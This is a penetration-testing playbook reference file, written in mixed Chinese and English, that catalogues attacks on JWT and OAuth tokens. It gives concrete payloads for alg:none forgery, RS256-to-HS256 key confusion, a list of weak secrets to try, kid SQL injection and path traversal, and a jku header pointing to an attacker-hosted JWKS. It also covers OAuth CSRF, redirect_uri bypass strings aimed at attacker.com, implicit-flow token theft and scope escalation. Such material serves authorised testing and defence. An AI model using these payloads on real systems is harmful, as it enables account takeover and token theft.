# JWT and OAuth Token Attacks — 完整载荷 · 工具链 · 利用细节

> 本文件是 `jwt-oauth-token-attacks` playbook 的**参考细节层**（P3 拆分产物）。薄核心 `SKILL.md` 只保留可执行核心（思路·执行契约·攻击面表·双 CHECKLIST）；**JWT 结构解析、五种攻击逐步利用、OAuth 各类流攻击细节**在此处，按需 `Read`。

> **secbrowser 等价原则**：所有"改 token 后重放"动作经 `codec.decode/encode {"op":"jwt"}` 重签 + `repeater.send`（保登录态）完成；`jwt_tool`/`hashcat`/`john` 等仅作离线辅助/人工作业项，不在本 playbook 以命令行主测。

---

## 1. JWT ANATOMY

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjEyMzQsInJvbGUiOiJ1c2VyIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
└─────────────────────┘ └────────────────────────────┘ └──────────────────────────────────────────┘
         HEADER                     PAYLOAD                           SIGNATURE
```

**Decode in terminal**:

```bash
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" | base64 -d
# → {"alg":"HS256","typ":"JWT"}

echo "eyJ1c2VySWQiOjEyMzQsInJvbGUiOiJ1c2VyIn0" | base64 -d
# → {"userId":1234,"role":"user"}
```

**Common claim targets** (modify to escalate):
```json
{
  "role": "admin",
  "isAdmin": true,
  "userId": OTHER_USER_ID,
  "email": "victim@target.com",
  "sub": "admin",
  "permissions": ["admin", "write", "delete"],
  "tier": "premium"
}
```

---

## 2. ATTACK 1 — ALGORITHM NONE (alg:none)

Server doesn't validate signature when algorithm is "none"/"None"/"NONE":

> **secbrowser 等价（落实「网页流执行适配」）**：抓包取 token（`browser.packetList` / `packet.intercept.*`）→ 用 `codec.decode/encode {"op":"jwt"}` 把 `alg` 改为 `none` 并重签（空签名）→ 用 `repeater.send` 带 `useBrowserSession:true` 重放，验证服务端是否跳过签名校验。

> **secbrowser 等价**：alg:none 变体由 `codec.decode/encode {"op":"jwt"}` 生成并通过 `repeater.send` 重放验证（见上「网页流执行适配」）。`jwt_tool` 属离线辅助，不再作为本 playbook 主测工具。

---

## 3. ATTACK 2 — RS256 TO HS256 KEY CONFUSION

**When server uses RS256** (asymmetric — RSA private key signs, public key verifies):
- Server's public key is often discoverable (JWKS endpoint, `/certs`, source code)
- Attack: tell server "this is HS256" → server verifies HS256 HMAC using **the public key as secret**

```bash
# Step 1: Obtain public key (PEM format)
# From: /api/.well-known/jwks.json → convert to PEM
# From: /certs endpoint
# From: 从 HTTPS 证书 / JWKS 提取公钥（本地操作）

# Step 2: 用 secbrowser `codec.decode/encode {"op":"jwt"}` 把 alg 改为 HS256，并以公钥 PEM 字节作为 HMAC 密钥重签（见上「网页流执行适配」）
# Step 3: 用 `repeater.send` 带 `useBrowserSession:true` 重放，验证服务端是否以公钥为密钥做 HMAC 校验
```

---

## 4. ATTACK 3 — JWT SECRET BRUTE FORCE

HMAC-based JWTs (HS256/HS384/HS512) with weak secret:

> **secbrowser 等价 / 缺口**：弱密钥先用 `codec.decode/encode {"op":"jwt"}` 试常见弱密钥（secret/password/123456…，见下「Common weak secrets」）并通过 `repeater.send` 重放；**离线字典爆破（原 `hashcat`/`john`/`jwt_tool -C`）无 secbrowser 等价 → 标记为人工作业项（不在本 playbook 以命令行主测）**。

**Common weak secrets to test manually**:
```
secret, password, 123456, qwerty, changeme, your-256-bit-secret,
APP_NAME, app_name, production, jwt_secret, SECRET_KEY
```

---

## 5. ATTACK 4 — kid (Key ID) INJECTION

The `kid` header parameter specifies which key to use for verification. No sanitization = injection:

### kid SQL Injection

```json
{"alg":"HS256","kid":"' UNION SELECT 'attacker_controlled_key' FROM dual--"}
```
If backend queries SQL: `SELECT key FROM keys WHERE kid = 'INPUT'`  
Result: HMAC key = `'attacker_controlled_key'` → forge any payload signed with this value.

### kid Path Traversal (file read)

```json
{"alg":"HS256","kid":"../../../../dev/null"}
```
Server reads `/dev/null` as key → empty string → sign token with empty HMAC.

```json
{"alg":"HS256","kid":"../../../../etc/hostname"}
```
Server reads hostname as key → forge tokens signed with hostname string.

---

## 6. ATTACK 5 — jku / x5u Header Injection

`jku` points to JSON Web Key Set URL. If not whitelisted:

```json
{"alg":"RS256","jku":"https://attacker.com/malicious-jwks.json","kid":"my-key"}
```

**Setup（本地人工作业项，非对目标发请求）**：
- 生成 RSA 密钥对、构造恶意 JWKS 并托管到可控域名，属本地/外部操作，不在本 playbook 以命令行主测（无 secbrowser 等价，标记为人工步骤）
- 用 `codec.decode/encode {"op":"jwt"}` 构造带 `jku` 指向恶意 JWKS 的 token（alg=RS256，kid 自定），再以 `repeater.send` 带 `useBrowserSession:true` 重放，验证服务端是否拉取并信任攻击者 JWKS
- 原 `jwt_tool -X s -ju` 自动化签名属离线辅助，不再作为本 playbook 主测工具

---

## 7. OAUTH 2.0 — STATE PARAMETER MISSING (CSRF)

State parameter prevents CSRF in OAuth. If missing:

```
Attack:
1. Click "Login with Google" → OAuth starts → intercept the redirect URL:
   https://accounts.google.com/oauth2/auth?client_id=APP_ID&redirect_uri=https://target.com/callback&state=MISSING_OR_PREDICTABLE&code=...

2. Get the authorization code (stop before exchanging it)
3. Craft URL: https://target.com/oauth/callback?code=ATTACKER_CODE
4. Victim clicks that URL → their session binds to ATTACKER's OAuth identity
→ ACCOUNT TAKEOVER
```

---

## 8. OAUTH — REDIRECT_URI BYPASS

Authorization codes are sent to `redirect_uri`. If validation is weak:

### Open Redirect in redirect_uri
```
Original: redirect_uri=https://target.com/callback
Attack:   redirect_uri=https://target.com/callback/../../../attacker.com
          redirect_uri=https://attacker.com.target.com/callback
          redirect_uri=https://target.com@attacker.com/callback
```

### Partial Path Match
```
Whitelist: https://target.com/callback
Attack: https://target.com/callback%2f../admin (URL path confusion)
        https://target.com/callbackXSS (prefix match only)
```

### Localhost / Development Redirect
```
redirect_uri=http://localhost/steal
redirect_uri=urn:ietf:wg:oauth:2.0:oob  (mobile apps)
```

---

## 9. OAUTH — IMPLICIT FLOW TOKEN THEFT

Implicit flow: token sent in URL fragment `#access_token=...`

**Fragment leakage scenarios**:
- Redirect to attacker page: fragment accessible via `document.referrer` or via `<script>window.location.href</script>` in target page
- Open redirect: `redirect_uri=https://target.com/open-redirect?url=https://attacker.com` → token in fragment lands at attacker's page

---

## 10. OAUTH — SCOPE ESCALATION

Request broader scope than authorized in authorization code:
```
Authorized scope: read:profile
Attack: During token exchange, add scope=admin or scope=read:admin
→ Does server grant requested scope or issued scope?
```

---

## 11. TOKEN LEAKAGE VECTORS

### Referer Header
Token in URL → page loads external resource → Referer leaks token:
```
https://target.com/dashboard#access_token=TOKEN
→ HTML loads: <img src="https://analytics.third-party.com/track">
→ Referer: https://target.com/dashboard#access_token=TOKEN
→ analytics.third-party.com sees token in Referer logs
```

### Server Logs
Access tokens sent in query parameters are stored in:
```
/var/log/nginx/access.log
/var/log/apache2/access.log
ELB/ALB logs (AWS)
CloudFront logs
CDN logs
```
